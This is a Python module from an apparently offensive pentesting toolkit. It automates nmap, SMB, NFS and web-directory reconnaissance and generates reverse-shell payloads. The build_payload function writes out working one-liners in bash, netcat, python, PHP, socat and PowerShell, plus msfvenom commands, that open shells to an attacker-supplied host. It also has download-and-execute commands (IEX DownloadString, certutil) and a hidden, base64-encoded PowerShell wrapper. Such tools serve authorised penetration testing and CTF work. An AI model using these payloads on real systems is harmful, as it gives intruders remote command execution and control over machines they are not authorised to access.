"""Reconnaissance scans, web enumeration, and reverse-shell payload generation."""

import base64
from ipaddress import ip_address
import re
import shlex
import shutil
import subprocess
import sys
from urllib.parse import quote, urlparse
from xml.etree import ElementTree

from annexes.config import safe_recon_name
from annexes.reports import write_scan_reports
from annexes.system import add_host, local_address


WORDLIST = "/usr/share/seclists/Discovery/Web-Content/common.txt"

WEB_ENUM_TOOLS = (
    (
        "whatweb",
        "whatweb",
        "Run whatweb to check for versioning?",
        "whatweb.txt",
        lambda url, out: ["whatweb", "-v", "-a3", "--log-verbose", str(out), url],
    ),
    (
        "wafw00f",
        "wafw00f",
        "Run wafw00f to check for firewalls?",
        "wafw00f.txt",
        lambda url, out: ["wafw00f", url, "-o", str(out)],
    ),
    (
        "gobuster",
        "gobuster",
        "Run gobuster dir scan?",
        "gobuster_anx.txt",
        lambda url, out: [
            "gobuster", "dir", "-u", url, "-e", "-r", "-k",
            "-w", WORDLIST, "-t", "100",
            "-x", "txt,pdf,aspx,php,html,doc", "-o", str(out),
        ],
    ),
)

PAYLOAD_DESCRIPTIONS = (
    ("Linux", (
        ("nc", "netcat traditional (mkfifo)"),
        ("nc-openbsd", "netcat with -e flag"),
        ("bash", "bash TCP interactive"),
        ("sh", "sh TCP interactive"),
        ("socat", "socat TCP full tty"),
        ("python", "python3 one-liner"),
        ("php-exec", "PHP fsockopen + exec"),
        ("php-proc", "PHP proc_open variant"),
        ("msf-lin", "msfvenom x64 shell_reverse_tcp (ELF)"),
        ("msf-met-lin", "msfvenom x64 meterpreter (ELF)"),
    )),
    ("Windows", (
        ("powercat", "powercat.ps1 remote script injection (IEX)"),
        ("conpty", "Invoke-ConPtyShell interactive PowerShell"),
        ("cmd", "cmd reverse shell download + exec"),
        ("ps-tcp", "powershell reverse shell one-liner"),
        ("msf-win", "msfvenom x64 shell_reverse_tcp (EXE)"),
        ("msf-met-win", "msfvenom x64 meterpreter (EXE)"),
    )),
    ("Web", (
        ("socat-web", "socat TCP full tty"),
        ("bash-web", "bash TCP interactive"),
        ("msf-aspx", "msfvenom Windows x64 meterpreter aspx"),
        ("msf-php", "msfvenom PHP meterpreter raw"),
        ("msf-jsp", "msfvenom Java meterpreter raw"),
    )),
)


def run_logged_command(command, *, check=False):
    formatted = shlex.join(str(part) for part in command)
    print(f"[EXEC] {formatted}\n")
    return subprocess.run(command, check=check)


def prompt_yes_no(prompt, *, default=True):
    if not sys.stdin.isatty():
        return False
    answer = input(prompt).strip().lower()
    if not answer:
        return default
    return answer in {"y", "yes"}


def scans_directory(project, target_name):
    recon_dir = project / "recon"
    if recon_dir.is_symlink():
        raise ValueError(f"Recon path must be a real directory: {recon_dir}")
    target_dir = recon_dir / safe_recon_name(target_name)
    if target_dir.is_symlink():
        raise ValueError(f"Recon path must be a real directory: {target_dir}")
    scans_dir = target_dir / "scans"
    if scans_dir.is_symlink():
        raise ValueError(f"Scans path must be a real directory: {scans_dir}")
    return scans_dir


def parse_open_tcp_ports(xml_path, gnmap_path=None):
    ports = set()
    if xml_path.is_file():
        root = ElementTree.parse(xml_path).getroot()
        for port in root.findall("host/ports/port"):
            if port.get("protocol") != "tcp":
                continue
            state = port.find("state")
            if state is not None and state.get("state") == "open":
                try:
                    ports.add(int(port.get("portid", "")))
                except ValueError:
                    continue
        return sorted(ports)

    if gnmap_path is not None and gnmap_path.is_file():
        for line in gnmap_path.read_text(encoding="utf-8", errors="replace").splitlines():
            if "Ports:" not in line:
                continue
            _, _, port_list = line.partition("Ports:")
            for field in port_list.split(","):
                parts = field.strip().split("/")
                if len(parts) >= 3 and parts[1] == "open" and parts[2] == "tcp" and parts[0].isdigit():
                    ports.add(int(parts[0]))
    return sorted(ports)


def extract_redirect_url(xml_path, nmap_path):
    if nmap_path.is_file():
        text = nmap_path.read_text(encoding="utf-8", errors="replace")
        match = re.search(r"Did not follow redirect to (https?://[^/\s]+)", text)
        if match:
            return match.group(1)
    if xml_path.is_file():
        root = ElementTree.parse(xml_path).getroot()
        for script in root.findall(".//script[@id='http-title']"):
            for elem in script.findall(".//elem[@key='redirect_url']"):
                value = (elem.text or "").strip()
                if value.startswith(("http://", "https://")):
                    return value
    return None


def normalize_web_url(target):
    url = target if re.match(r"^https?://", target, re.IGNORECASE) else f"http://{target}"
    return url.rstrip("/")


def run_web_enum(
    project, target, *, run_all=False, whatweb=False, wafw00f=False, gobuster=False, recon_name=None
):
    target_url = normalize_web_url(target)
    folder_name = recon_name or urlparse(target_url).hostname
    if not folder_name:
        raise ValueError(f"Could not determine target host from: {target!r}")
    log_dir = scans_directory(project, folder_name)
    log_dir.mkdir(parents=True, exist_ok=True)

    selected = {"whatweb": whatweb, "wafw00f": wafw00f, "gobuster": gobuster}
    explicit = run_all or any(selected.values())
    if not explicit and not sys.stdin.isatty():
        raise ValueError("Specify --all or a tool flag (--whatweb, --wafw00f, --go) when non-interactive")

    print(f"[*] Starting Web Enumeration on: {target_url}")
    if not explicit:
        print("[+] Interactive Web Discovery Mode")

    for key, executable, question, filename, build_command in WEB_ENUM_TOOLS:
        should_run = (run_all or selected[key]) if explicit else prompt_yes_no(f"[?] {question} [Y/n] ")
        if not should_run:
            continue
        if shutil.which(executable) is None:
            print(f"[!] {executable} is not installed", file=sys.stderr)
            continue
        output_path = log_dir / filename
        print(f"[*] Running {key}...")
        result = run_logged_command(build_command(target_url, output_path))
        if result.returncode != 0:
            print(f"[!] {key} failed (exit {result.returncode})", file=sys.stderr)


def save_scan_reports(log_dir):
    try:
        paths = write_scan_reports(log_dir, log_dir.parent, target_label=log_dir.parent.name)
    except (OSError, ValueError) as error:
        print(f"[!] Could not save scan report: {error}", file=sys.stderr)
        return
    for path in paths:
        print(f"[+] Saved {path}")


def scan_target(project, target, *, udp=False):
    if shutil.which("nmap") is None:
        raise ValueError("nmap is required for scan")

    log_dir = scans_directory(project, target)
    log_dir.mkdir(parents=True, exist_ok=True)

    fullscan_base = log_dir / "fullscan"
    print(f"[*] Starting Fast TCP Scan on {target}...")
    run_logged_command(
        ["nmap", "-Pn", "-v", "-p-", "--max-retries", "1", "--min-rate", "1000", "-oA", str(fullscan_base), target],
        check=True,
    )

    ports = parse_open_tcp_ports(fullscan_base.with_suffix(".xml"), fullscan_base.with_suffix(".gnmap"))
    if ports:
        port_spec = ",".join(str(port) for port in ports)
        print(f"[+] Open TCP Ports: {port_spec}")
        detailed_base = log_dir / "detailed"
        print("[*] Starting Version/Script Scan on active ports...")
        run_logged_command(
            ["nmap", "-Pn", "-n", "-sV", "-sC", "-p", port_spec, "-T4", "-oA", str(detailed_base), target],
            check=True,
        )
    else:
        print("[!] No open TCP ports found. (Try running standard nmap manually)", file=sys.stderr)
        detailed_base = None

    if udp:
        print("[*] UDP Scan requested. Prompting for sudo...")
        print("[*] Starting UDP Top 100...")
        run_logged_command(
            ["sudo", "--", "nmap", "-v", "-Pn", "-sU", "--top-ports", "100", "-T4", "-oA", str(log_dir / "udp-100"), target],
            check=True,
        )
        print("[+] UDP Done")

    if not ports or detailed_base is None:
        save_scan_reports(log_dir)
        return

    target_url = f"http://{target}"
    redirect_url = extract_redirect_url(detailed_base.with_suffix(".xml"), detailed_base.with_suffix(".nmap"))
    if redirect_url:
        hostname = urlparse(redirect_url).hostname
        print(f"[*] Detected redirect to URL: {redirect_url}")
        if hostname:
            try:
                ip_address(target)
                is_ip = True
            except ValueError:
                is_ip = False
            if is_ip and prompt_yes_no(f"[?] Add {target} {hostname} to /etc/hosts? [Y/n] "):
                add_host(target, hostname)
                target_url = redirect_url.rstrip("/")

    if 2049 in ports:
        print("[+] NFS detected!")
        if shutil.which("showmount") is None:
            print("[!] showmount is not installed", file=sys.stderr)
        else:
            nfs_result = subprocess.run(
                ["showmount", "-e", target], capture_output=True, text=True, check=False
            )
            if nfs_result.stdout:
                print(nfs_result.stdout, end="")
                (log_dir / "nfs_shares.txt").write_text(nfs_result.stdout, encoding="utf-8")
            if nfs_result.returncode != 0 and nfs_result.stderr:
                print(nfs_result.stderr, end="", file=sys.stderr)

    if 445 in ports:
        detailed_nmap = detailed_base.with_suffix(".nmap")
        banner = detailed_nmap.read_text(encoding="utf-8", errors="replace") if detailed_nmap.is_file() else ""
        if "microsoft-ds" in banner.lower():
            print("[+] Windows SMB (microsoft-ds) detected!")
            if prompt_yes_no("[?] Run Enum4linux-ng? [Y/n] "):
                if shutil.which("enum4linux-ng") is None:
                    print("[!] enum4linux-ng is not installed", file=sys.stderr)
                else:
                    enum_result = run_logged_command(
                        ["enum4linux-ng", "-A", target, "-oA", str(log_dir / "enum4linux")]
                    )
                    if enum_result.returncode != 0:
                        print("[!] enum4linux-ng failed", file=sys.stderr)
        else:
            print("[*] SMB detected but banner does not match 'microsoft-ds'. Likely Linux/Samba.")

    web_target = None
    if 80 in ports:
        web_target = target_url
    elif 443 in ports:
        web_target = target_url if target_url.startswith("https://") else f"https://{target}"
    if web_target:
        print("[+] Web detected!")
        if sys.stdin.isatty():
            run_web_enum(project, web_target, recon_name=target)
        else:
            print(f"[*] Run 'anx webenum {web_target} --all' to enumerate web services non-interactively.")

    save_scan_reports(log_dir)


def format_payload_list(default_lhost=None):
    host = default_lhost or local_address()
    lines = [
        "Payload Generator Usage:",
        "  anx rev <type> [lhost] <lport> [--b64|--url]",
        "",
        f"If [lhost] is omitted, it automatically falls back to your local address ({host}).",
        "",
        "Modifiers (append at the end):",
        "  --b64             Encode payload for Windows PowerShell (-enc / UTF-16LE)",
        "  --url             URL encode the payload",
        "",
        "Available Types:",
    ]
    for group, entries in PAYLOAD_DESCRIPTIONS:
        lines.append(f"  #### {group} ####")
        for name, description in entries:
            lines.append(f"  {name:<18} {description}")
        lines.append("")
    return "\n".join(lines).rstrip()


def build_payload(payload_type, lhost, lport):
    port = str(lport)
    builders = {
        "nc": lambda: (None, f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {lhost} {port} >/tmp/f"),
        "nc-openbsd": lambda: (None, f"nc -e /bin/sh {lhost} {port}"),
        "bash": lambda: (None, f"bash -i >& /dev/tcp/{lhost}/{port} 0>&1"),
        "bash-web": lambda: (None, f"bash -c 'bash -i >& /dev/tcp/{lhost}/{port} 0>&1';"),
        "sh": lambda: (None, f"/bin/sh -i < /dev/tcp/{lhost}/{port} >&0 2>&1"),
        "python": lambda: (
            None,
            "python3 -c 'import socket,subprocess,os;"
            f's=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{port}));'
            'os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);'
            'p=subprocess.call(["/bin/sh","-i"]);\'',
        ),
        "php-exec": lambda: (
            None,
            f'php -r \'$sock=fsockopen("{lhost}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\'',
        ),
        "php-proc": lambda: (
            None,
            f'php -r \'$s=fsockopen("{lhost}",{port});$p=proc_open("/bin/sh",array(0=>$s,1=>$s,2=>$s),$pipes);\'',
        ),
        "msf-lin": lambda: (
            None,
            f"msfvenom -p linux/x64/shell_reverse_tcp LHOST={lhost} LPORT={port} -f elf -o shell.elf",
        ),
        "msf-met-lin": lambda: (
            None,
            f"msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={port} -f elf -o met.elf",
        ),
        "msf-win": lambda: (
            None,
            f"msfvenom -p windows/x64/shell/reverse_tcp LHOST={lhost} LPORT={port} -f exe -o shell.exe",
        ),
        "msf-met-win": lambda: (
            None,
            f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={port} -f exe -o met.exe",
        ),
        "socat": lambda: (
            f"Listener:\nsocat -dd file:`tty`,raw,echo=0 TCP-LISTEN:{port}\n\nPayload:",
            f"socat -dd EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane TCP:{lhost}:{port}",
        ),
        "socat-web": lambda: (
            f"Listener:\nsocat TCP-LISTEN:{port},reuseaddr,fork PTY,stderr,setsid,sigint,sane\n\nPayload:",
            f"socat TCP:{lhost}:{port} EXEC:'bash -li',pty,stderr,setsid,sigint,sane",
        ),
        "msf-php": lambda: (
            None,
            f"msfvenom -p php/meterpreter_reverse_tcp LHOST={lhost} LPORT={port} -f raw > shell.php",
        ),
        "msf-aspx": lambda: (
            None,
            f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={port} -f aspx -o shell.aspx",
        ),
        "msf-jsp": lambda: (
            None,
            f"msfvenom -p java/jsp_shell_reverse_tcp LHOST={lhost} LPORT={port} -f raw -o shell.jsp",
        ),
        "powercat": lambda: (
            None,
            f'powershell -c "IEX(New-Object System.Net.WebClient).DownloadString(\'http://{lhost}/powercat.ps1\');'
            f'powercat -c {lhost} -p {port} -e cmd"',
        ),
        "conpty": lambda: (
            f"Listener:\nstty raw -echo; (stty size; cat) | nc -lvnp {port}\n\nPayload:",
            f"powershell -c IEX(IWR http://{lhost}/shells/Invoke-ConPtyShell.ps1 -UseBasicParsing); "
            f"Invoke-ConPtyShell {lhost} {port}",
        ),
        "cmd": lambda: (
            "Generate Shell:\nmsfvenom -p windows/x64/shell_reverse_tcp "
            f"LHOST={lhost} LPORT={port} -f exe -o rev.exe\n\nPayload:",
            f"certutil.exe -f -urlcache -split http://{lhost}/rev.exe c:\\windows\\temp\\rev.exe "
            "&& cmd.exe /c c:\\windows\\temp\\rev.exe",
        ),
        "ps-tcp": lambda: (
            None,
            f'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(\'{lhost}\',{port});'
            "$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};"
            "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;"
            "$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
            "$sendback = (iex $data 2>&1 | Out-String );"
            "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
            "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
            '$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"',
        ),
    }
    builder = builders.get(payload_type)
    if builder is None:
        raise ValueError(f"Unknown payload type: {payload_type}. Run 'anx rev list' for options.")
    return builder()


def encode_payload(payload, *, encode_b64=False, encode_url=False):
    if encode_b64 and encode_url:
        raise ValueError("Choose either --b64 or --url, not both")
    if encode_b64:
        stripped = payload.strip()
        if not re.match(r"^powershell(\.exe)?\s+", stripped, re.IGNORECASE):
            return base64.b64encode(stripped.encode("utf-8")).decode("ascii")
        command = re.sub(
            r"^powershell(\.exe)?\s+(-[a-zA-Z]+\s+)*-c\s+", "", stripped, flags=re.IGNORECASE
        )
        if len(command) >= 2 and command[0] == command[-1] and command[0] in {"'", '"'}:
            command = command[1:-1]
        encoded = base64.b64encode(command.encode("utf-16le")).decode("ascii")
        return f"powershell -nop -w hidden -e {encoded}"
    if encode_url:
        return quote(payload)
    return payload


def generate_payload(payload_type, lhost=None, lport=None, *, encode_b64=False, encode_url=False):
    if not payload_type or payload_type == "list":
        print(format_payload_list(lhost))
        return
    if lport is None:
        raise ValueError("Port required. Usage: anx rev <type> [LHOST] <LPORT>")
    resolved_host = lhost or local_address()
    prelude, payload = build_payload(payload_type, resolved_host, lport)
    if prelude:
        print(prelude)
    print(encode_payload(payload, encode_b64=encode_b64, encode_url=encode_url))
